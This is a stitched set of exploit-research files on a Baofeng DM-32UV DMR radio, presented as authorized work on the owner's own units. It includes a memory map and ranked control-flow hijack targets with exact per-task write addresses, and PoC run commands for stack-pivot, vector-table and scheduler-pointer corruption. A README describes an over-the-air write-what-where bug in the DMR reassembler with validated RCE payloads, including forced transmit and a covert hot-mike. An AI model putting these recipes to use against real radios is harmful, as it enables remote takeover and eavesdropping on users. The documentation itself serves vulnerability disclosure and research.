             │      TCB+0x00 StkPtr  TCB+0x20 NamePtr               (P6, full reg+PC control);
             │      TCB+0x28 Entry   TCB+0x37 prio                  TCB+0x28 Entry (used on (re)start)
 0x00030000  │   ── TASK STACKS / saved frames ───────────── RW   FLOW  **StkPtr+0x40 and StkPtr+0x48** = the two
             │      (the 2-stage frame of section 2)                PC slots (P5). THE single-word primitive.
 0x00042238  │   OSTCBCurPtr                                  RW   FLOW  ctx-save target (*cur.StkPtr). VALID-StkPtr
             │                                                           fake TCB=1:1 clean; sentinel StkPtr=HW-fault
 0x000429e4  │   OSTCBHighRdyPtr (+ OSRdyList / OSPrioTbl)     RW   FLOW  ctx-restore target. P9a: OSSched RECOMPUTES
             │                                                           it every schedule -> not a durable 1-write
 0x000423ec  │   OS_AppTimeTickHookPtr = 0x030e112e          RW   FLOW  code ptr called EVERY tick (~1ms, ISR ctx)
 0x000423xx  │   NULL app hooks (TaskSw/Idle/Stat/...)        RW   FLOW  write a code ptr -> kernel calls it
 0x00050000  │   dbg2 PRIVATE exec region (RWX)              RWX  stage  put shellcode here; CALL it (P4) or point
 0x00056540  │   free gap 0x56540..0x56600 (NOT canary'd)    RWX  stage  a frame/hook/vector at it
 0x00058000  └ end IRAM
 ------------------------------------------------------------------------------------------------------------
 0x18000000  ┌ SRAM2 (ISR scratch)                           RW   -     0x18000bcc = saved ISR SP image
 0x18007b00  │   scratch word used by tests/payload sinks    RW   -
 0x18008000  └ end SRAM2
 ------------------------------------------------------------------------------------------------------------
 0x0300c000  ┌ XIP FLASH: code + const (OSTimeGet 0x0306c12c, RO   (call CALL can *call* any code here; cannot
             │   app resume 0x03067ea6, version 0x030ae720)         *write* it — stores are no-ops, P3)
 0x030e1080  │   dbg2 blob (tramp/fault entry/tick tramp)     RO
 0x030e8000  │   rfoundry codec slot (DDRC)                   RO
 0x030fffff  └ end flash
 ============================================================================================================
 RANK for flow redirection:  1) StkPtr+0x48 (reversible, 1-word, HW-proven)   2) TCB.StkPtr->fake frame (full
 regs, HW-proven; keep r4/r6 cloned)   3) tick hook 0x423ec (periodic, HW-proven)   4) vector table VBR[16]
 (HW-proven; advance EPC in the handler)   5) OSTCBHighRdyPtr 0x429e4 (self-healing: recomputed each schedule)
 6) OSTCBCurPtr 0x42238 (1:1 with a VALID fake StkPtr; a sentinel StkPtr is HW-only fatal)   7) CALL (cleanest
 RCE, no task corruption at all).
```

--------------------------------------------------------------------------------------------------------------
<a id="doc-firmware-writeups-memory-corruption-primitives-md--6-safety--method-notes"></a>
#### 6. Safety / method notes
- Any CPU fault -> dbg2 `dbg_fault_c` captures the record then enters `service_loop(HALT_FAULT)` = **controlled
  full-radio freeze** (`halt_mode=3`), recovered by dbg2 RESET (warm reboot ~0.36 s, persistent state kept).
  The destructive sentinel tests + the P9b HW fault used this deliberately (Led Manage / ScanDisp / benign
  resume targets, 1 reboot each; Radio A now at **boot 9**, 7 resets, all recovered, canary_ok).
- P6 (register control), P8 (vector), P9a (HighRdy) are reversible and were run with the gap/vector restored
  afterward. The reversible redirect (+0x48) and all of P1-P4/P7 are non-destructive and need no reboot.
- **CurPtr corruption is HW-destructive ONLY with an invalid fake StkPtr (P9b).** With a valid cloned StkPtr
  (P9c) it is 1:1 clean on QEMU and HW. Still keep RESET ready for any CurPtr work; P9a (HighRdy) is safe
  (self-healing). All three (P9a/b/c) were validated against QEMU.
- dbg2's write path is probe-guarded (`pwrite`/`reply_fault`), so even a store to read-only flash cannot freeze
  the radio — it returns a fault or a no-op.
- Radio A left clean: gadget gap (0x56540) zeroed, HighRdy/vectors restored, benign tasks self-healed
  (+0x48=0x03067ea6), running, canary_ok, OSTCBCurPtr back to idle 0x4284c/0x3825c.

<a id="doc-firmware-writeups-memory-corruption-primitives-md--7-evidence--scripts-scratchpad"></a>
#### 7. Evidence / scripts (scratchpad)
- validate_11.py  — the 1:1 harness (safe / enum / scan / redir / reset).  qemu_safe.json, hw_safe.json,
  hw_redir.json, hw_scan_48.json, hw_scan_40.json, hw_scan_34.json.
- scan_all.py / find_pc_offset.py  — full-frame PC-controllability map (fixed harness).
- p6.py  — P6 fake-frame register control (10/10, clones r4/r6).  p8.py — P8 vector redirect via `trap 0`.
- p9.py  — P9 experiments A (CurPtr save-hijack) + B (HighRdy recompute).  p9b.py — safe HighRdy-only HW run
  (hw_p9b.json: recomputed_by_OSSched=true, healthy).  **p9c.py — CurPtr with a VALID cloned StkPtr**
  (hw_p9c.json / qemu_p9c.json: both clean, CurPtr reverts — the A/B that pinned the P9b discrepancy).
  find_highrdy.py — located OSTCBHighRdyPtr=0x429e4.
- probe_entry.py, regmap.py  — frame<->register map & entry state.
- g_redir.S/.bin (chain-back), g_regdump, g_vec (EPC-advancing trap handler), g_trap, g_probe  — gadgets.
- Cross-refs: rtos_flow_redirection_targets.md (targets, corrected offsets), radioA_dbg2_flash_and_hw_tests.md.


---

<a id="doc-firmware-writeups-poc-readme-md"></a>
## Firmware/writeups/poc/README.md

<a id="doc-firmware-writeups-poc-readme-md--poc-scripts--hardware-evidence--flow-redirection-primitives-p6--p8--p9"></a>
### PoC scripts + hardware evidence — flow-redirection primitives (P6 / P8 / P9)

Authorized research on the **owner's own** DM-32UV (`.032`, C-SKY CK803S, µC/OS-III). These are the raw
scripts that produced the per-primitive QEMU-vs-hardware results tabulated in
[`../memory_corruption_primitives.md`](#doc-firmware-writeups-memory-corruption-primitives-md) and
[`../control_flow_redirection_target_catalog.md`](#doc-firmware-writeups-control-flow-redirection-target-catalog-md), together
with the JSON each run emitted on **Radio A** (build `c5e2572a`) and, for P9c, on QEMU.

They are preserved as an evidence record. The private absolute paths from the research box were replaced
with repo-relative / env-var defaults; nothing else was changed.

<a id="doc-firmware-writeups-poc-readme-md--prerequisites-not-fully-redistributed"></a>
#### Prerequisites (not fully redistributed)
Each script drives the **dbg2 debuglink host** (`../../modded_stock_debuglink/dbg2/host/dbg2.py`, shipped)
and reads a dbg2-patched app image to resolve task-name strings. The clean/patched firmware images
themselves are **not redistributed** (Baofeng copyright; the flash dump also carries the bench radio's
per-unit calibration sector) — see [`../../audited_firmware/AUDIT_SCOPE.md`](#doc-firmware-audited-firmware-audit-scope-md).

`validate_11.py` resolves both automatically, with overrides:
- `DM32_DBG2` — path to the `modded_stock_debuglink/dbg2` dir (default: repo-relative).
- `DM32_APP_BIN` — the dbg2 app/full image for `H.Image()` (default: newest `dbg2/out/DM32_032_dbg2_*_{app,full}.bin`;
  the repo ships `c5e2572a_full.bin`). Point this at a `*_app.bin` if task-name enumeration comes up empty.

`PORT` is either a QEMU serial socket (`socket://127.0.0.1:NNNN`) or the radio's serial port
(`/dev/cu.usbserial-XXXXX`). **Confirm the port is Radio A first:** `dbg2.py --port <PORT> ping` → `UCOS-DBG1`.

<a id="doc-firmware-writeups-poc-readme-md--files"></a>
#### Files
| script | primitive | evidence | notes |
|--------|-----------|----------|-------|
| `validate_11.py` | shared harness: `safe` / `enum` / `scan` / `redir` / `reset` | — | import this; the Pn scripts reuse its `link`/`enum_tasks`/`OSTCBCUR` |
| `p6.py`  | **P6** full register control via a fake `TCB.StkPtr` frame | `hw_p6.json` | 10/10 GPRs + PC; r4(+0x10)/r6(+0x18) kept cloned (restore derefs them). **DESTRUCTIVE** to the target task → RESET after |
| `p8.py`  | **P8** vector-table redirect (`VBR[16]`=0x10040, `trap #0`) | `hw_p8.json` | handler must advance EPC before `rte`; reversible (restores the vector) |
| `p9.py`  | **P9** A+B scheduler-pointer corruption (combined) | — | experiment A (`OSTCBCurPtr` save-hijack) returned `BAD_STATE` on hardware → refined into p9b/p9c below |
| `p9b.py` | **P9b** `OSTCBHighRdyPtr`@0x429e4 ← valid clone (SAFE) | `hw_p9b.json` | HighRdy is **self-healing**: OSSched recomputes it each schedule (`recomputed_by_OSSched: true`) |
| `p9c.py` | **P9c** `OSTCBCurPtr`@0x42238 ← fake TCB with a **VALID** cloned StkPtr | `hw_p9c.json`, `qemu_p9c.json` | 1:1 clean on **both** HW and QEMU; CurPtr reverts to idle `0x4284c` |
| `p9_locate.py` | locate `OSTCBHighRdyPtr` (read-only) | — | halts repeatedly, finds BSS words that track the live `OSTCBCurPtr` |

Gadget blobs (CK803S machine code, staged into the free IRAM gap): `g_regdump.bin` (P6 register-dump),
`g_vec.bin` + `g_trap.bin` (P8 handler + `trap #0` trigger), `g_redir.bin` (the reversible +0x48 redirect
gadget used by `validate_11 redir`). The `g_redir.bin` byte sequence is also documented inline in
`../../modded_stock_debuglink/dbg2/SKILL.md`.

<a id="doc-firmware-writeups-poc-readme-md--the-p9-result-the-one-qemuhw-divergence"></a>
##### The P9 result (the one QEMU↔HW divergence)
`p9c.json` (valid cloned StkPtr) is **identical** on hardware and QEMU — so corrupting `OSTCBCurPtr` is *not*
fatal per se. The hardware-only fault seen earlier came from a fake TCB whose StkPtr was an **invalid
sentinel**: hardware dereferences `*OSTCBCurPtr->StkPtr` in the debuglink halt/resume window (its halt lands
in the prio-0 ISR Queue Task) and QEMU does not. **Rule: build fake scheduler TCBs with a valid StkPtr.**

<a id="doc-firmware-writeups-poc-readme-md--running-safe-first"></a>
#### Running (safe first)
```
cd Firmware/writeups/poc
python3 ../../modded_stock_debuglink/dbg2/host/dbg2.py --port <PORT> ping     # expect UCOS-DBG1
python3 validate_11.py safe <PORT>                                           # non-destructive battery
python3 p9b.py <PORT>                                                        # SAFE (reversible, self-heal)
python3 p9c.py <PORT>                                                        # reversible; keep RESET ready
python3 p8.py  <PORT>                                                        # reversible vector redirect
python3 p6.py  <PORT> "Led Manage"                                           # DESTRUCTIVE to the task
```

<a id="doc-firmware-writeups-poc-readme-md--hard-safety-rules"></a>
#### HARD SAFETY RULES
1. **A CPU fault freezes the whole radio** (`halt_mode=3`); recover with `dbg2.py --port <PORT> reset`
   (warm reboot ~0.36 s). Run anything that can fault a task **only on a benign task** (e.g. `Led Manage`),
   deliberately, never unattended. Prefer QEMU (restartable) for wedge-prone work.
2. **Ping to confirm port↔radio before every op** — the mapping drifts; only Radio A has the debuglink.
3. These scripts **poke RAM only** (no flash writes). Persisting anything needs `python3 -m rfoundry flash`
   (update mode) — never stubtool/flash_self/reflash.sh, and never the QEMU-only patches or the bootloader.


---

<a id="doc-firmware-writeups-rtos-flow-redirection-targets-md"></a>
## Firmware/writeups/rtos_flow_redirection_targets.md

<a id="doc-firmware-writeups-rtos-flow-redirection-targets-md--µcos-iii-flow-redirection-targets-on-dm-32uv-032-radio-a-live-via-dbg2"></a>
### µC/OS-III flow-redirection targets on DM-32UV .032 (Radio A, live via dbg2)

Authorized research on the owner's own radio. Addresses first read live from Radio A (build 56a12e4f) and
cross-checked against out/DM32_032_dbg2_*_app.bin. Scripts: scratchpad rtos_enum.py / rtos_enum2.py,
find_pc_offset.py, probe_entry.py, regmap.py, redir_test.py.

> **CORRECTION 2026-12-03 (this session).** The original section A claimed the saved resume PC was at
> **StkPtr+0x34**. That is WRONG and is why the first task-redirect PoC wedged the (emulated) radio.
> Ground-truth testing in QEMU (poke an even/unmapped sentinel into each frame slot, resume, read the
> captured fault EPC) proves the resume PC is at **StkPtr+0x48** (value 0x03067ea6, identical in every
> blocked task). **StkPtr+0x34 is saved r13** — overwriting it corrupts a live register, not the PC, so the
> task crashes/hangs after resuming. Sections A, B and the ranking below are rewritten accordingly. The
> reversible redirect is now proven working (marker fires in-context, task self-heals, 0 CPU faults) on two
> tasks in QEMU. See memory_corruption_primitives.md for the full writeup.

> **UPDATE 2026-12-03 (HW validation).** Re-validated 1:1 on the physical radio. The context restore is
> **two-stage**, so there are **two** PC-control slots, both confirmed on hardware by the sentinel-EPC method
> (EPC==0xDEADBEE0): **StkPtr+0x40** (OSCtxSw stage-1 resume PC, value 0x00010988) and **StkPtr+0x48** (stage-2
> `rte` EPC, value 0x03067ea6 for app tasks). +0x48 is the clean, reversible slot (demonstrated non-destructively
> on Radio A's Led Manage: marker fired, 0 CPU faults, self-healed). +0x34 (r13) is NOT PC on hardware either.
> An earlier QEMU scan that showed +0x40 as "not PC" was a harness bug (grabbed our own manual-halt record); the
> fixed harness agrees QEMU==HW. Full matrix + ASCII memory maps: memory_corruption_primitives.md.

Memory classes and writability (all proven by dbg2's own operation / tests):
- IRAM  0x00010000..0x0002f02c  (vector table, kernel code shadow) — WRITABLE (dbg2 wrote the vector table here).
- IRAM/SRAM 0x0002f02c..0x00058000 (kernel BSS, all task stacks, TCBs, hook ptrs) — WRITABLE (dbg2 pokes 0x42xxx; also the dbg2-private exec region 0x50000..0x58000).
- SRAM2 0x18000000..0x18008000  (ISR scratch, 0x18007b00 used by the watch tests) — WRITABLE.
- XIP flash 0x0300c000..0x030fffff — code, NOT writable by CPU stores (verified: store is a silent no-op; only the bootloader/rfoundry can change it).
So every object below sits in writable RAM. The dbg2 `poke`/`writew` primitive already reaches all of them.

<a id="doc-firmware-writeups-rtos-flow-redirection-targets-md--a-per-task-saved-resume-pc---stkptr0x48--best-single-word-primitive"></a>
#### A. Per-task saved resume PC  — **StkPtr+0x48**  (BEST single-word primitive)
Every blocked task was switched out through the same kernel path (OS_Pend / OSTimeDly -> OSSched -> OSCtxSw),
so the saved context frame is identical across tasks. **Verified** frame layout (offsets from StkPtr = TCB+0x00),
confirmed by a register-dump gadget run as the resumed task in QEMU:

```
  +0x08..+0x34 = saved r2..r13   (contiguous: +0x08=r2 +0x0c=r3 +0x10=r4 +0x14=r5 +0x18=r6 +0x1c=r7
                                   +0x20=r8 +0x24=r9 +0x28=r10 +0x2c=r11 +0x30=r12 +0x34=r13)
  +0x3c, +0x44 = saved PSR copies (0x80000140 = supervisor | EE | IE)
  +0x48        = saved r15  ==  RESUME PC  (0x03067ea6 in EVERY blocked task)   <-- overwrite this
  (restore pops the frame; SP on entry to the resumed code = StkPtr + 0x4c)
```

Restore mechanism (proven): the context switch does effectively `ldm r2-r13,(sp) ; ... ; ld.w r15,(sp,0x48) ; rts`.
So **+0x48 is loaded into r15 and `rts` jumps to it**. Overwrite StkPtr+0x48 of a chosen task and the next time
the scheduler runs that task, your value becomes PC and the task executes it on its own stack, in task context
(IE enabled, PSR already supervisor). One 4-byte poke, reversible.

Entry register state when your code gets control (measured): r15 = your gadget address (the value you wrote),
r0..r14 = the task's genuine saved values, SP already frame-popped, PSR = 0x80000140. To continue the task
normally, chain back EXACTLY as the stock restore would: set `r15 = 0x03067ea6` and `rts`. This is self-healing —
once the task resumes and later blocks again it rebuilds a fresh frame with +0x48 = 0x03067ea6, so no cleanup of
the frame is needed (only zero any staged gadget).

Pick a task that runs soon without user input (Led Manage, task ScanDisp, Tick/Timer/Stat tasks reschedule on
timers; `keys`/menu/rx/tx tasks need activity). StkPtr is live and moves — re-read TCB+0x00 right before writing.

| task | prio | TCB | StkPtr (live, re-read) | **write addr = StkPtr+0x48** | task entry fn (TCB+0x28) |
|------|-----:|-----|-----------|-----------------------------|--------------------------|
| task ShutDown   |    5 | 0x000390f4 | 0x00030664 | 0x000306ac | 0x0301b438 |
| SlotTimer       |    6 | 0x00034900 | 0x00036b2c | 0x00036b74 | 0x03028f14 |
| keys            |    7 | 0x00038bb0 | 0x00038f6c | 0x00038fb4 | 0x03012ce0 |
| keyTime         |    8 | 0x00038c78 | 0x00030448 | 0x00030490 | 0x0301523c |
| task usb        |   11 | 0x0003dc80 | 0x00031254 | 0x0003129c | 0x0302ae90 |
| txslot          |   12 | 0x00035238 | 0x00035700 | 0x00035748 | 0x0002d58c |
| rxslot          |   18 | 0x00037be0 | 0x00037504 | 0x0003754c | 0x030233c4 |
| task sound      |   19 | 0x0003baf8 | 0x00030f00 | 0x00030f48 | 0x03022b24 |
| task psint      |   20 | 0x000380fc | 0x0002f554 | 0x0002f59c | 0x0305e3c0 |
| task gps        |   21 | 0x00038934 | 0x00030050 | 0x00030098 | 0x030117b8 |
| CclTraffic      |   22 | 0x00036cec | 0x00033e90 | 0x00033ed8 | 0x0301e4b8 |
| rxcsbk          |   23 | 0x00036bf8 | 0x00034344 | 0x0003438c | 0x030204a0 |
| rxvoice         |   24 | 0x0003623c | 0x00037aec | 0x00037b34 | 0x0302018c |
| txmsg           |   25 | 0x00034438 | 0x000370d4 | 0x0003711c | 0x0301f8d0 |
| rxmsg           |   26 | 0x00035300 | 0x000360d0 | 0x00036118 | 0x0301fa5c |
| record          |   27 | 0x0003513c | 0x00035bc4 | 0x00035c0c | 0x03020d08 |
| task CodeSw     |   28 | 0x0003dfc4 | 0x00031d48 | 0x00031d90 | 0x03031cb0 |
| task menu       |   31 | 0x0003e270 | 0x00032780 | 0x000327c8 | 0x030401e4 |
| task SqlCheck   |   35 | 0x0003825c | 0x0002f964 | 0x0002f9ac | 0x0305fb74 |
| task CallDisp   |   36 | 0x0003dd48 | 0x000316e0 | 0x00031728 | 0x0302d8d8 |
| task InputAlter |   37 | 0x0003eaa0 | 0x000334ec | 0x00033534 | 0x03059c90 |
| Tick Task       |   59 | 0x00042250 | 0x00041fb4 | 0x00041ffc | 0x00013c34 |
| Timer Task      |   58 | 0x00042324 | 0x00041d1c | 0x00041d64 | 0x0306a660 |
| Stat Task       |   60 | 0x00042918 | 0x00040e58 | 0x00040ea0 | 0x03069c84 |
| Idle Task       |   63 | 0x0004284c | 0x000421e4 | 0x0004222c | — |
| ISR Queue Task  |    0 | 0x0004277c | 0x00041b44 | 0x00041b8c | 0x0001183c |
(write address = the listed StkPtr + 0x48; always re-read StkPtr live first.)

<a id="doc-firmware-writeups-rtos-flow-redirection-targets-md--b-os_tcbstkptr---tcb0x00--strongest-full-register-control---proven-on-hardware-p6-11"></a>
#### B. OS_TCB.StkPtr  — TCB+0x00  (STRONGEST: full register control)  — PROVEN ON HARDWARE (P6, 1:1)
Instead of the single PC word, repoint a task's StkPtr at a fake 0x4c-byte frame you build in free RAM (the
dbg2-free gap 0x00056540, or scratch SRAM). Lay it out per section A: your r2..r13 at +0x08..+0x34, a valid PSR
0x80000140 at +0x3c and +0x44, and your PC at +0x48. On the next switch INTO that task the restore loads all
those registers and `rts`es to your +0x48 -> full register control, not just PC. **HW result: 10/10 of the
sentinel-able GPRs are attacker-controlled AND PC = your gadget, identical QEMU and hardware.** **Caveat
(learned the hard way): r4(+0x10) and r6(+0x18) are dereferenced by the restore trampoline, so they must stay
cloned from a real frame** — sentinels there fault instead of giving control. Also +0x00/+0x04 are working
pointers. => always clone a real frame as the template and overwrite only the slots you need. TCB bases are in
the table above; StkPtr is the first word. (Script: scratchpad/p6.py.)

<a id="doc-firmware-writeups-rtos-flow-redirection-targets-md--c-vector-table--vbr-0x00010000--iram-writable---isrexception-redirect"></a>
#### C. Vector table @ VBR 0x00010000  (IRAM, writable)  — ISR/exception redirect
32x u32 handler pointers. Live state:
    vec 0        -> 0x0300c000 (_start, reset)            [stock]
    vec 7        -> 0x0300c08c                            [stock; dbg2 deliberately left this one]
    vec 1..6,8..31 -> 0x030e1160 (dbg2 _dbg_fault_entry)  [dbg2 owns these now]
Overwriting a vector entry redirects the next exception/IRQ of that number. dbg2 currently owns most; for an
independent redirect use a vector dbg2 left (0 reset, 7) or restore+reclaim one. PSR[23:16] carries the vector
number on entry. Most direct ISR-context redirect, but collides with dbg2's fault capture.
**PROVEN ON HARDWARE (P8, 1:1):** staged a trap handler in the free gap, pointed `VBR[16]` (0x10040) at it, fired
`trap 0` via CALL -> handler ran in exception context (marker 0xBEEF0001 @0x18007b20), then restored the vector.
**C-SKY gotcha that wedged the first attempt:** `trap` sets EPC to the trap instruction itself, so a plain `rte`
re-executes the trap forever (infinite loop, dead link). The handler MUST advance EPC
(`mfcr r2,epc; addi r2,4; mtcr r2,epc`) before `rte`. With that fix it is identical QEMU/HW. (Script: p8.py.)

<a id="doc-firmware-writeups-rtos-flow-redirection-targets-md--d-os_apptimetickhookptr--0x000423ec---called-every-os-tick-proven-live-code-ptr"></a>
#### D. OS_AppTimeTickHookPtr @ 0x000423ec  — called every OS tick (PROVEN live code ptr)
Live value 0x030e112e (= dbg2 _dbg_tick_tramp; dbg2 hijacks exactly this slot). Writing a code pointer here makes
the kernel call it every tick (~1 ms) in tick-ISR context. Highest-frequency app-level redirect. The other
µC/OS-III app hooks (TaskCreate/Del/Return/Sw/Idle/Stat) are NULL in stock -> writing a code pointer into any of
those slots gets it called by the kernel too; their exact BSS addresses were not pinned (need OSTaskSwHook /
OS_IdleTask literal-pool disassembly -> follow-up).

<a id="doc-firmware-writeups-rtos-flow-redirection-targets-md--e-scheduler-pointers-kernel-bss-0x400000x44000---both-now-located-and-hw-tested-2026-12-03"></a>
#### E. Scheduler pointers (kernel BSS 0x40000..0x44000)  — both now located AND HW-tested (2026-12-03)
- **OSTCBCurPtr @ 0x00042238** (= 0x4284c idle now). OSCtxSw saves the outgoing context to *OSTCBCurPtr.StkPtr.
  **A/B result (P9b vs P9c, chased 2026-12-03) — the fault is StkPtr-validity-dependent, not CurPtr-per-se:**
  - **P9c — fake TCB with a VALID (cloned) StkPtr: 1:1 CLEAN on QEMU *and* hardware** (CurPtr reverts to idle
    0x4284c on its own, radio healthy). Corrupting CurPtr is NOT fatal by itself.
  - **P9b — fake TCB with an INVALID (sentinel) StkPtr: QEMU tolerates it, HARDWARE faults** (CPU fault
    vec6/trace, EPC 0x0306c12c=OSTimeGet, prio-0 ISR Queue Task) — recovered by RESET.
  **Root cause (confirmed by the A/B): hardware dereferences `*OSTCBCurPtr->StkPtr` in the halt/resume window
  (the HW halt lands in the prio-0 ISR Queue Task); QEMU does not (halt lands in idle) before the scheduler
  reverts CurPtr.** So a VALID StkPtr satisfies the HW deref and both agree; a sentinel StkPtr is an HW-only
  landmine. => when corrupting a scheduler TCB pointer, build the fake TCB with a VALID StkPtr, and confirm on
  hardware (QEMU will not show the sentinel fault).
- **OSTCBHighRdyPtr @ 0x000429e4** (CONFIRMED — no longer a follow-up). Located by scanning IRAM .text for the
  literal 0x42238 (OSTCBCurPtr); **0x429e4 is its paired literal in the OSCtxSw/OSSched pools** (0x106b8,
  0x10848, 0x109b0, ...), i.e. the two scheduler globals are loaded together. It reads = the current/next task
  (idle 0x4284c when quiescent) and **tracks OSTCBCurPtr**. **HW test (P9a, 1:1 with QEMU): pointing HighRdy at a
  fake TCB clone is SELF-HEALING** — the next `OSSched` recomputes HighRdy from the ready list and overwrites
  your value (reverts to idle 0x4284c) on both QEMU and hardware. So HighRdy is NOT a durable one-write redirect;
  to exploit it you must win the window between your write and the next schedule, or corrupt the ready-list
  inputs (OSRdyList[]/OSPrioTbl) that OSSched recomputes *from*. Other TCB-pointing candidate words (for the
  ready list / prio table): 0x42310, 0x42748, 0x4274c, 0x42838, 0x40b98/0x429d4, 0x41b00/0x41b30/0x42908/0x429d8,
  0x41de0/0x4230c/0x423e4, 0x4290c.

<a id="doc-firmware-writeups-rtos-flow-redirection-targets-md--f-timer-callbacks-os_tmrcallbackptr--timer-task-prio-58--tcb-0x42324"></a>
#### F. Timer callbacks (OS_TMR.CallbackPtr) — Timer Task prio 58 @ TCB 0x42324
The Timer Task runs armed software-timer callbacks (a clean fn-ptr + arg call). No named OS_TMR with a code
callback was found live, so the wheel looks empty / callbacks are registered on demand. If a feature arms a timer,
its OS_TMR.CallbackPtr becomes a high-value "call fn(arg)" target. Re-scan during DMR RX/TX or menu -> follow-up.

<a id="doc-firmware-writeups-rtos-flow-redirection-targets-md--ranking-for-flow-redirection-all-top-items-now-hw-proven-11"></a>
#### Ranking for flow redirection (all top items now HW-proven 1:1)
1. **StkPtr+0x48 saved PC (A)** — one poke, task context, reversible & self-healing. Start here. (HW-proven.)
2. **TCB.StkPtr -> fake frame (B)** — full register control, 10/10 GPRs + PC. (HW-proven; keep r4/r6 cloned.)
3. **OS_AppTimeTickHookPtr 0x423ec (D)** — periodic, tick-ISR ctx; currently dbg2-owned (live code ptr proven).
4. **Vector table VBR[16] 0x10040 (C)** — ISR/exception ctx. (HW-proven; advance EPC in the handler.)
5. **OSTCBHighRdyPtr 0x429e4 (E)** — located & HW-tested, but SELF-HEALING (OSSched recomputes each schedule) =>
   not a durable single-write; win the pre-schedule window or corrupt OSRdyList/OSPrioTbl instead.
6. OSTCBCurPtr 0x42238 (E) — 1:1 clean with a VALID fake-TCB StkPtr; a sentinel StkPtr is an HW-only fault
   (QEMU won't show it). The one QEMU/HW discrepancy, now A/B-pinned (P9b vs P9c).
7. Timer callbacks (F) — empty wheel; re-scan during DMR RX/TX or menu -> follow-up.

<a id="doc-firmware-writeups-rtos-flow-redirection-targets-md--do-we-need-to-add-more-to-dbg2--assessment-updated"></a>
#### "Do we need to add more to dbg2?" — assessment (updated)
poke/writew already writes every target; no new primitive is strictly required to overwrite them. Since the
original assessment, the highest-value addition — a **CALL command** (set r0..r3 + branch to any address on a
scratch stack, return r0) — has been **built, QEMU-validated, flashed, and proven on real hardware** (CMD_CALL
0x17; see memory_corruption_primitives.md). That gives repeatable arbitrary-call RCE without corrupting a live
task. Remaining optional adds: (2) a "stage fake context + atomically repoint TCB.StkPtr" helper; (3) a live
TCB/scheduler walk command so targets don't drift between runs.


---

<a id="doc-framereassembler-readme-md"></a>
## FrameReassembler/README.md

<a id="doc-framereassembler-readme-md--dmr-frame-reassembler-bug-2--dm-32uv-stock-032"></a>
### DMR Frame Reassembler (bug #2) — DM-32UV stock .032

Write-what-where in the DMR data-block reassembler. **This is the validated, RF-reachable remote
primitive** — confirmed in QEMU full-path *and* on the real stock radio (arbitrary RAM write → code
execution → visible LED-on RCE). Unlike bug #1, nothing here is retracted.

Target: Baofeng DM-32UV (DP570UV), C-SKY CK803S, XIP @ 0x03000000, firmware v1.01.032.
Authorized research on the owner's own radios; all RF conducted/attenuated (SDR → 80 dB pad → radio).

---

<a id="doc-framereassembler-readme-md---validated--four-complete-rf-payloads"></a>
#### ✅ VALIDATED — four complete RF payloads

The [four-PoC suite](RFProofs/README.md) now demonstrates a CPS flag, visible LCD `PWNED`, bounded PTT, and sustained hotmike on real hardware. The clean hotmike trial on pristine `.032` yielded at least 45.03 seconds of independently captured return RF and 44.88 seconds of decoded DMR/AMBE audio. Each uses one self-completing 83-block message and the common idle hook. See [replay instructions and evidence](RFProofs/README.md).

<a id="doc-framereassembler-readme-md---validated--the-primitive"></a>
#### ✅ VALIDATED — the primitive

Reassembler `0x03024fd8` strips the first 2 bytes (DBSN+CRC-9) of each confirmed data block and
appends the remaining 10 payload bytes at an **offset counter** that the attacker controls via the
block sequence — an **unbounded `memcpy`-style write** whose destination and content are both
attacker-chosen. Key RAM:
- **RX struct `0x3bfd4`**, reassembly buffer **`0x3c02e`**, offset counter **`0x3c358`**.
- Writing past the buffer with a chosen counter = arbitrary write (write-what-where).

Proven in real QEMU (full receive path, single-stepped) and weaponized to PC + argument control.
See `writeups/STOCK_BUG2_WEAPONIZATION.md`, `writeups/ONEPAGER_DMR_REASSEMBLER_WWW.{md,pdf}`,
`memory_notes/dm32-stock-lc-oob.md`.

<a id="doc-framereassembler-readme-md---validated--on-real-hardware-rce"></a>
#### ✅ VALIDATED — on real hardware (RCE)

On the real stock .032 (Radio A, debuglink): bug #2 OTA write-what-where placed arbitrary address +
content (34 B shellcode intact), then code execution via the µC/OS tick hook
`OS_AppTimeTickHookPtr @ 0x423ec` (=0 unused; set → runs every tick). Result: **visible LED-on RCE**
(DR `0x14100000`→0x07, EXT_PORTA→e7), replayable. See `memory_notes/dm32-live-injection-findings.md`,
`memory_notes/dm32-screen-poc-qemu.md`, and `tools/led_rce/`.

<a id="doc-framereassembler-readme-md---validated--the-proven-rf-write-recipe"></a>
#### ✅ VALIDATED — the proven RF write recipe

The preferred complete-payload recipe is now **one self-completing frame, `retries=0`, one replay**. Its CRC fixup preserves the exact final write and prevents later retry copies from undoing the hijacked counter. The older `retries=4 + reps=2` recipe remains useful historical evidence for its specific short writes; it is not a universal requirement. See [`../RFProofs/README.md`](RFProofs/README.md), `writeups/DM32_BUG2_RF_WRITE_RECIPE.md`, and the earlier OTA result logs.

> Note: the primitives were proven under FreeRTOS, re-modeled for µC/OS-III (the stock RTOS), and
> **fired 1:1 on real hardware (2026-12-03, build c5e2572a)**: the context frame was verified live and the
> **TCB-StkPtr → fake-frame stack pivot yields 10/10 attacker-chosen GPRs + PC** (keep r4/r6 cloned; two-stage
> restore — PC at StkPtr+0x40 **and** +0x48, +0x34 = r13). See `Firmware/writeups/EXPLOIT_PRIMITIVES_UCOS.md`
> §1.6, `Firmware/writeups/DM32_032_LIVE_TARGET_MAP.md` target #5, and `Firmware/modded_stock_debuglink/dbg2/`.

---

<a id="doc-framereassembler-readme-md--files"></a>
#### Files
- `writeups/` — DM32_BUG2_RF_WRITE_RECIPE (the recipe), STOCK_BUG2_WEAPONIZATION, the reassembler
  one-pager (md + pdf), OTA result logs, and IQ_DECODE (a full receive of a proven replay waveform:
  framing, WWW geometry, and `RCEFLAG` reversed down to its exact IQ samples / file-byte offsets).
- `memory_notes/` — bug #2 writeup, the real-hardware RCE findings, the screen PoC.
- `tools/` — sorted by SDR target (see `tools/README.md`): `tools/both/` (`tx_crash.py`,
  `bug2_regwrite.py`, `bug2_rx2tx.py` — `--radio` either SDR), `tools/bladerf/`
  (`clean_stock_led_rce.py`, `run_rf_rce.py` — OTA LED-RCE), `tools/debuglink/led_rce.py` (serial, no
  SDR), `tools/payloads/` (radio-side `.S`+`.bin` stubs), `tools/lib/` (framing deps + `live.py`
  debuglink client). Bench identities (ports/IDs/SDRs) are in the Firmware folder's notes.
- `iq/` — captures sorted by SDR: `iq/bladerf/poc_bug2_dos.sc16` (the DoS march) and
  `iq/hackrf/offset_vectors/` (the write-positioning vectors); see `iq/README.md`.


---

<a id="doc-framereassembler-iq-readme-md"></a>
## FrameReassembler/iq/README.md

